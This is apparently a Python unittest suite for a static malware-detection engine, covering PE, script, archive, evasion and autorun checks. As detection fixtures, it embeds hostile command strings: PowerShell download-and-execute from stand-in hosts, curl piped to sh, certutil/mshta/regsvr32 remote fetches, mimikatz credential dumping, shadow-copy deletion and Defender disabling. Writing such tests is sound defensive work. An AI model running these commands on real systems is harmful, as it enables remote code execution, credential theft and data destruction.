import base64
import json
import struct
import tempfile
import time
import unittest
import zipfile
from pathlib import Path
import sys

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from detection import (
    HashCache, analyze_sample, extract_strings, scan_autorun_artifacts,
)


def rule_ids(result):
    return {f["rule_id"] for f in result["findings"]}


def make_pe(**overrides):
    pe = {
        "is_64bit": True,
        "sections": [
            {"name": ".text", "entropy": 5.5, "raw_size": 4096,
             "virtual_size": 4096, "virtual_address": 0x1000,
             "pointer_to_raw_data": 0x400, "characteristics": 0x60000020},
            {"name": ".rdata", "entropy": 4.0, "raw_size": 2048,
             "virtual_size": 2048, "virtual_address": 0x2000,
             "pointer_to_raw_data": 0x1400, "characteristics": 0x40000040},
        ],
        "imported_dlls": ["kernel32.dll", "user32.dll", "advapi32.dll"],
        "imported_functions": {
            "kernel32.dll": ["CreateFileW", "ReadFile", "CloseHandle",
                             "GetProcAddress", "LoadLibraryW"],
            "user32.dll": ["MessageBoxW"],
            "advapi32.dll": ["RegOpenKeyExW"],
        },
        "characteristics": 0x22,
        "timestamp": 1700000000,
        "cert_present": True,
        "tls_callbacks": False,
        "overlay_size": 0,
        "entry_point_rva": 0x1000,
        "dll_characteristics": 0x0140,  # ASLR | DEP
    }
    pe.update(overrides)
    return pe


class IdentityTests(unittest.TestCase):
    def test_exe_content_named_pdf(self):
        r = analyze_sample(b"MZ" + b"\x00" * 200, "invoice.pdf")
        self.assertIn("extension_magic_mismatch", rule_ids(r))
        self.assertGreater(r["layer_scores"]["identity"], 0)

    def test_exe_content_named_jpg_and_txt(self):
        for name in ("photo.jpg", "notes.txt"):
            r = analyze_sample(b"MZ" + b"\x90" * 100, name)
            self.assertIn("extension_magic_mismatch", rule_ids(r), name)

    def test_script_named_exe(self):
        r = analyze_sample(b"@echo off\npowershell -c whoami\n", "setup.exe")
        self.assertIn("script_named_executable", rule_ids(r))

    def test_double_extension(self):
        r = analyze_sample(b"MZ" + b"\x00" * 100, "invoice.pdf.exe")
        self.assertIn("double_extension", rule_ids(r))

    def test_lnk_magic(self):
        data = b"L\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 64
        r = analyze_sample(data, "document.lnk")
        self.assertIn("lnk_shortcut", rule_ids(r))

    def test_ole_magic(self):
        data = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64
        r = analyze_sample(data, "report.doc")
        self.assertIn("ole_legacy_office", rule_ids(r))

    def test_office_macro_zip_entries(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "doc.docx"
            with zipfile.ZipFile(path, "w") as zf:
                zf.writestr("word/vbaProject.bin", b"\x00" * 10)
                zf.writestr("[Content_Types].xml", "<x/>")
            r = analyze_sample(path.read_bytes(), "doc.docx", file_path=path)
            self.assertIn("office_macro_entries", rule_ids(r))

    def test_matching_pdf_is_quiet(self):
        r = analyze_sample(b"%PDF-1.7\nhello\n", "doc.pdf")
        self.assertNotIn("extension_magic_mismatch", rule_ids(r))


class PeStructureTests(unittest.TestCase):
    def test_benign_pe_low_score(self):
        r = analyze_sample(b"MZ" + b"\x00" * 512, "app.exe", pe=make_pe())
        self.assertEqual(r["layer_scores"]["pe_structure"], 0)

    def test_packed_rwx_packer_section(self):
        pe = make_pe(sections=[{
            "name": "UPX1", "entropy": 7.9, "raw_size": 8192,
            "virtual_size": 8192, "virtual_address": 0x1000,
            "pointer_to_raw_data": 0x400,
            "characteristics": 0xE0000000}])
        ids = rule_ids(analyze_sample(b"MZ" + b"\x00" * 100, "a.exe", pe=pe))
        self.assertTrue({"high_entropy_section", "rwx_section",
                         "packer_section_name"} <= ids)

    def test_tiny_imports_high_entropy(self):
        pe = make_pe(
            sections=[{"name": ".text", "entropy": 7.5, "raw_size": 4096,
                       "virtual_size": 4096, "virtual_address": 0x1000,
                       "pointer_to_raw_data": 0x400,
                       "characteristics": 0x60000020}],
            imported_dlls=["kernel32.dll"],
            imported_functions={"kernel32.dll": ["LoadLibraryA"]})
        ids = rule_ids(analyze_sample(b"MZ" + b"\x00" * 100, "a.exe", pe=pe))
        self.assertIn("tiny_imports_high_entropy", ids)

    def test_overlay_tls_unsigned(self):
        pe = make_pe(overlay_size=50000, tls_callbacks=True,
                     cert_present=False)
        ids = rule_ids(analyze_sample(b"MZ" + b"\x00" * 100, "a.exe", pe=pe))
        self.assertTrue({"large_overlay", "tls_callbacks",
                         "unsigned_executable"} <= ids)

    def test_timestamps(self):
        for ts, expected in ((0, "timestamp_zero"),
                             (int(time.time()) + 10 * 86400, "timestamp_future"),
                             (500000000, "timestamp_pre2000")):
            ids = rule_ids(analyze_sample(
                b"MZ" + b"\x00" * 10, "a.exe", pe=make_pe(timestamp=ts)))
            self.assertIn(expected, ids, ts)

    def test_entry_point_outside_and_last_section(self):
        ids = rule_ids(analyze_sample(
            b"MZ" + b"\x00" * 10, "a.exe",
            pe=make_pe(entry_point_rva=0x9000)))
        self.assertIn("entry_point_outside_sections", ids)
        ids = rule_ids(analyze_sample(
            b"MZ" + b"\x00" * 10, "a.exe",
            pe=make_pe(entry_point_rva=0x2100)))
        self.assertIn("entry_point_last_section", ids)

    def test_missing_mitigations(self):
        ids = rule_ids(analyze_sample(
            b"MZ" + b"\x00" * 10, "a.exe",
            pe=make_pe(dll_characteristics=0)))
        self.assertIn("missing_mitigations", ids)

    def test_malformed_pe_dict_never_raises(self):
        for pe in ({"sections": "nope"}, {"sections": [None, 42, {}]},
                   {"timestamp": "x", "dll_characteristics": None}, {}, None):
            r = analyze_sample(b"MZ" + b"\x00" * 10, "a.exe", pe=pe)
            self.assertIn("findings", r)


class StaticRuleTests(unittest.TestCase):
    def test_injection_combo_from_imports(self):
        pe = make_pe(imported_functions={"kernel32.dll": [
            "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"]})
        ids = rule_ids(analyze_sample(b"MZ" + b"\x00" * 10, "a.exe", pe=pe))
        self.assertIn("injection_api_combo", ids)

    def test_hollowing_and_keylogging_combos(self):
        data = (b"NtUnmapViewOfSection WriteProcessMemory "
                b"SetWindowsHookEx GetAsyncKeyState")
        ids = rule_ids(analyze_sample(data, "a.exe"))
        self.assertTrue({"process_hollowing_combo", "keylogging_combo"} <= ids)

    def test_credential_persistence_defense_strings(self):
        data = (b"sekurlsa::logonpasswords lsass Login Data "
                b"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run "
                b"Set-MpPreference -DisableRealtimeMonitoring "
                b"vssadmin delete shadows")
        r = analyze_sample(data, "a.exe")
        ids = rule_ids(r)
        self.assertTrue({"credential_access_strings", "persistence_strings",
                         "defense_impairment_strings"} <= ids)
        sev = {f["rule_id"]: f["severity"] for f in r["findings"]}
        self.assertEqual(sev["defense_impairment_strings"], "critical")

    def test_download_execute_and_anti_debug(self):
        data = b"URLDownloadToFile IsDebuggerPresent http://evil.example.com/x"
        ids = rule_ids(analyze_sample(data, "a.exe"))
        self.assertTrue({"download_execute_strings", "anti_debug_apis"} <= ids)

    def test_winexec_with_url(self):
        ids = rule_ids(analyze_sample(
            b"WinExec https://example.com/payload", "a.exe"))
        self.assertIn("download_and_execute", ids)

    def test_ransomware_and_bitcoin(self):
        data = (b"Your files have been encrypted! Send payment to "
                b"1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa or visit "
                b"abcdefghijklmnop.onion")
        ids = rule_ids(analyze_sample(data, "readme.txt"))
        self.assertTrue({"ransomware_strings",
                         "extortion_payment_indicator"} <= ids)

    def test_embedded_pe(self):
        inner = bytearray(512)
        inner[0:2] = b"MZ"
        struct.pack_into("<I", inner, 0x3C, 0x80)
        inner[0x80:0x84] = b"PE\x00\x00"
        data = b"JUNKJUNK" + bytes(inner)
        self.assertIn("embedded_pe", rule_ids(analyze_sample(data, "a.bin")))

    def test_shellcode_alloc_strings(self):
        ids = rule_ids(analyze_sample(
            b"VirtualAlloc PAGE_EXECUTE_READWRITE", "a.exe"))
        self.assertIn("shellcode_alloc_combo", ids)


class ScriptTests(unittest.TestCase):
    def test_powershell_encoded_command_decoded(self):
        inner = "IEX (New-Object Net.WebClient).DownloadString('http://bad.example.com/x')"
        blob = base64.b64encode(inner.encode("utf-16-le")).decode()
        r = analyze_sample(f"powershell -enc {blob}".encode(), "run.ps1")
        self.assertIn("ps_encoded_command", rule_ids(r))
        finding = next(f for f in r["findings"]
                       if f["rule_id"] == "ps_encoded_command")
        self.assertEqual(finding["severity"], "high")

    def test_script_patterns(self):
        samples = [
            (b"IEX $x", "ps_invoke_expression"),
            (b"(New-Object Net.WebClient).DownloadString($u)",
             "ps_download_string"),
            (b"certutil -urlcache -f http://x.example.com/a.exe a.exe",
             "certutil_urlcache"),
            (b"bitsadmin /transfer job http://x.example.com/a a",
             "bitsadmin_transfer"),
            (b"mshta http://x.example.com/a.hta", "mshta_remote"),
            (b"rundll32 javascript:alert(1)", "rundll32_script"),
            (b"regsvr32 /s /n /u /i:http://x.example.com/a.sct scrobj.dll",
             "regsvr32_remote"),
            (b"wscript.exe run.vbs", "script_host"),
            (b"curl http://x.example.com/s.sh | sh", "curl_pipe_shell"),
            (b"[Convert]::FromBase64String($s)", "from_base64_string"),
            (b"powershell -windowstyle hidden -noprofile -noninteractive",
             "ps_hidden_window"),
            (b"%COMSPEC% /c start x", "batch_comspec"),
            (b'Set s = CreateObject("WScript.Shell")', "vbs_shell_run"),
        ]
        for data, expected in samples:
            self.assertIn(expected, rule_ids(analyze_sample(data, "s.txt")),
                          data)

    def test_base64_blob_and_long_line(self):
        blob = base64.b64encode(bytes(range(256)) * 2).decode()
        ids = rule_ids(analyze_sample(blob.encode(), "s.ps1"))
        self.assertIn("base64_obfuscation", ids)
        ids = rule_ids(analyze_sample(b"$x='" + b"A" * 2000 + b"'", "s.ps1"))
        self.assertIn("long_line_obfuscation", ids)

    def test_binary_is_not_long_line(self):
        ids = rule_ids(analyze_sample(b"MZ" + b"\x00" * 5000, "a.exe"))
        self.assertNotIn("long_line_obfuscation", ids)


class ContainerTests(unittest.TestCase):
    def _zip(self, td, entries, name="bundle.zip", compression=zipfile.ZIP_DEFLATED):
        path = Path(td) / name
        with zipfile.ZipFile(path, "w", compression) as zf:
            for arcname, data in entries:
                zf.writestr(arcname, data)
        return path

    def test_container_summary_and_entries(self):
        with tempfile.TemporaryDirectory() as td:
            path = self._zip(td, [
                ("setup.exe", b"MZ" + b"\x00" * 10),
                ("inner.zip", b"PK\x03\x04" + b"\x00" * 10),
                ("invoice.pdf.exe", b"MZ"),
                ("../escape.txt", b"x"),
                ("readme.txt", b"hi"),
            ])
            r = analyze_sample(path.read_bytes(), "bundle.zip", file_path=path)
            ids = rule_ids(r)
            self.assertTrue({"nested_archive_entries", "executable_entries",
                             "double_extension_entries",
                             "path_traversal_entries"} <= ids)
            self.assertEqual(r["archive"]["entry_count"], 5)
            self.assertIn("setup.exe", r["archive"]["executable_entries"])

    def test_zip_bomb_ratio(self):
        with tempfile.TemporaryDirectory() as td:
            path = self._zip(td, [("big.bin", b"\x00" * (2 * 1024 * 1024))])
            r = analyze_sample(path.read_bytes(), "b.zip", file_path=path)
            self.assertIn("zip_bomb_ratio", rule_ids(r))
            self.assertGreater(r["archive"]["compression_ratio"], 50)

    def test_encrypted_entry_flag(self):
        with tempfile.TemporaryDirectory() as td:
            path = self._zip(td, [("secret.txt", b"hello")])
            raw = bytearray(path.read_bytes())
            # Set the encryption flag bit in local + central headers.
            raw[6] |= 0x01
            central = raw.find(b"PK\x01\x02")
            raw[central + 8] |= 0x01
            path.write_bytes(bytes(raw))
            r = analyze_sample(bytes(raw), "b.zip", file_path=path)
            self.assertIn("encrypted_entries", rule_ids(r))

    def test_non_zip_file_path_archive_none(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "a.txt"
            path.write_bytes(b"hello")
            r = analyze_sample(b"hello", "a.txt", file_path=path)
            self.assertIsNone(r["archive"])

    def test_missing_file_path_never_raises(self):
        r = analyze_sample(b"hello", "a.zip", file_path="/nonexistent/x.zip")
        self.assertIsNone(r["archive"])


class EvasionAndIndicatorTests(unittest.TestCase):
    def test_vm_artifact_strings(self):
        data = (b"VBoxGuest VBoxService vmtoolsd VEN_80EE 080027 "
                b"QEMU HARDDISK innotek")
        r = analyze_sample(data, "a.exe")
        self.assertTrue(any("VirtualBox" in t
                            for t in r["evasion_techniques"]))
        self.assertTrue(any("QEMU" in t for t in r["evasion_techniques"]))
        for f in r["findings"]:
            if f["layer"] == "evasion_detection":
                self.assertIn(f["severity"], ("info", "low", "medium"))

    def test_sandbox_and_timing_checks(self):
        data = b"GetCursorPos GetLastInputInfo Sleep GetTickCount cpuid rdtsc"
        r = analyze_sample(data, "a.exe")
        self.assertTrue(any("Timing" in t for t in r["evasion_techniques"]))
        self.assertTrue(any("CPUID" in t for t in r["evasion_techniques"]))

    def test_indicators_validated(self):
        data = (b"visit http://evil.example.com/path?x=1 or 192.168.1.50 "
                b"kernel32.dll version 1.2.3.4 bad..domain www.good-site.org "
                b"999.999.999.999")
        ind = analyze_sample(data, "a.txt")["indicators"]
        self.assertIn("http://evil.example.com/path?x=1", ind["urls"])
        self.assertIn("192.168.1.50", ind["ips"])
        self.assertIn("evil.example.com", ind["domains"])
        self.assertIn("www.good-site.org", ind["domains"])
        self.assertNotIn("kernel32.dll", ind["domains"])
        self.assertNotIn("999.999.999.999", ind["ips"])

    def test_indicator_cap(self):
        data = " ".join(f"http://h{i}.example.com/" for i in range(80)).encode()
        ind = analyze_sample(data, "a.txt")["indicators"]
        self.assertLessEqual(len(ind["urls"]), 50)


class CustomRuleAndRobustnessTests(unittest.TestCase):
    def test_custom_rule_match(self):
        r = analyze_sample(b"contains SecretMarker here", "a.txt",
                           custom_rules=[{"id": "mine", "pattern": "secretmarker",
                                          "severity": "high", "score": 40,
                                          "title": "My marker"}])
        self.assertIn("mine", rule_ids(r))

    def test_invalid_custom_rules_ignored(self):
        bad = [None, 42, {}, {"pattern": "", "severity": "high", "score": 1},
               {"pattern": "x", "severity": "bogus", "score": 1},
               {"pattern": "hello", "severity": "high", "score": "lots"},
               {"pattern": 123, "severity": "high", "score": 1}]
        r = analyze_sample(b"hello world", "a.txt", custom_rules=bad)
        self.assertEqual(r["findings"], [])

    def test_malformed_inputs_never_raise(self):
        for data, name in ((b"", ""), (None, None), (b"\x00" * 10, "x"),
                           (bytearray(b"MZ"), "a.pdf")):
            r = analyze_sample(data, name, pe="junk", custom_rules="junk")
            self.assertEqual(set(r["layer_scores"]),
                             {"identity", "static_rules", "pe_structure",
                              "scripts", "container", "evasion_detection"})

    def test_benign_sample_low_score(self):
        r = analyze_sample(
            b"The quarterly report is ready. See https://example.com/report\n",
            "report.txt")
        total = sum(r["layer_scores"].values())
        self.assertLess(total, 10)

    def test_evidence_and_findings_bounded(self):
        data = ("sekurlsa " * 500 + "x" * 5000).encode()
        r = analyze_sample(data, "a.txt")
        self.assertLessEqual(len(r["findings"]), 200)
        for f in r["findings"]:
            self.assertLessEqual(len(f["evidence"]), 200)
            self.assertIn(f["severity"],
                          ("info", "low", "medium", "high", "critical"))
            self.assertIsInstance(f["score"], int)


class ExtractStringsTests(unittest.TestCase):
    def test_ascii_and_utf16(self):
        data = b"\x00hello world\x00" + "wide string here".encode("utf-16-le")
        strings = extract_strings(data)
        self.assertIn("hello world", strings)
        self.assertIn("wide string here", strings)

    def test_min_len_and_cap(self):
        self.assertEqual(extract_strings(b"ab\x00cd", min_len=4), [])
        many = b"\x00".join(b"string%03d" % i for i in range(50))
        self.assertLessEqual(len(extract_strings(many, cap=5)), 5)

    def test_bad_input(self):
        self.assertEqual(extract_strings(None), [])


class HashCacheTests(unittest.TestCase):
    def test_put_get_roundtrip(self):
        with tempfile.TemporaryDirectory() as td:
            cache = HashCache(Path(td) / "sub" / "cache.json")
            self.assertIsNone(cache.get("a" * 64))
            cache.put("A" * 64, {"verdict": "clean", "score": 3})
            self.assertEqual(cache.get("a" * 64),
                             {"verdict": "clean", "score": 3})

    def test_ttl_expiry(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "cache.json"
            cache = HashCache(path)
            cache.put("b" * 64, {"x": 1})
            data = json.loads(path.read_text())
            data["b" * 64]["_cached_at"] = time.time() - 40 * 86400
            path.write_text(json.dumps(data))
            self.assertIsNone(cache.get("b" * 64))            # default 30d
            self.assertEqual(cache.get("b" * 64, ttl_days=90), {"x": 1})

    def test_corrupt_file_tolerated(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "cache.json"
            path.write_text("{not json!!")
            cache = HashCache(path)
            self.assertIsNone(cache.get("c" * 64))
            cache.put("c" * 64, {"ok": True})  # overwrites corruption
            self.assertEqual(cache.get("c" * 64), {"ok": True})


class AutorunScanTests(unittest.TestCase):
    def test_scan_finds_artifacts(self):
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "autorun.inf").write_text("[autorun]\nopen=evil.exe\n")
            startup = root / "AppData" / "Startup"
            startup.mkdir(parents=True)
            (startup / "helper.bat").write_text("@echo hi\n")
            (root / "persist.reg").write_text(
                "Windows Registry Editor\n"
                "[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\"
                "CurrentVersion\\Run]\n\"x\"=\"evil.exe\"\n")
            (root / "task.xml").write_text(
                "<Task><Actions><Exec><Command>evil.exe</Command>"
                "</Exec></Actions></Task>")
            systemd = root / ".config" / "systemd" / "user"
            systemd.mkdir(parents=True)
            (systemd / "helper.service").write_text(
                "[Service]\nExecStart=/tmp/helper\n")
            cron = root / "cron.d"
            cron.mkdir()
            (cron / "job").write_text("*/5 * * * * root /tmp/helper\n")
            autostart = root / ".config" / "autostart"
            autostart.mkdir(parents=True)
            (autostart / "helper.desktop").write_text(
                "[Desktop Entry]\nExec=/tmp/helper\n")
            (root / "notes.txt").write_text("nothing to see\n")

            findings = scan_autorun_artifacts(root)
            ids = {f["rule_id"] for f in findings}
            self.assertTrue(
                {"autorun_inf", "startup_folder_entry", "registry_run_key",
                 "scheduled_task_xml", "systemd_service", "cron_entry",
                 "desktop_autostart"} <= ids, ids)
            self.assertTrue(all(f["layer"] == "autorun" for f in findings))

    def test_scan_missing_root(self):
        self.assertEqual(scan_autorun_artifacts(Path("/nonexistent/xyz")), [])

    def test_scan_clean_folder(self):
        with tempfile.TemporaryDirectory() as td:
            (Path(td) / "readme.txt").write_text("hello\n")
            self.assertEqual(scan_autorun_artifacts(Path(td)), [])


if __name__ == "__main__":
    unittest.main()
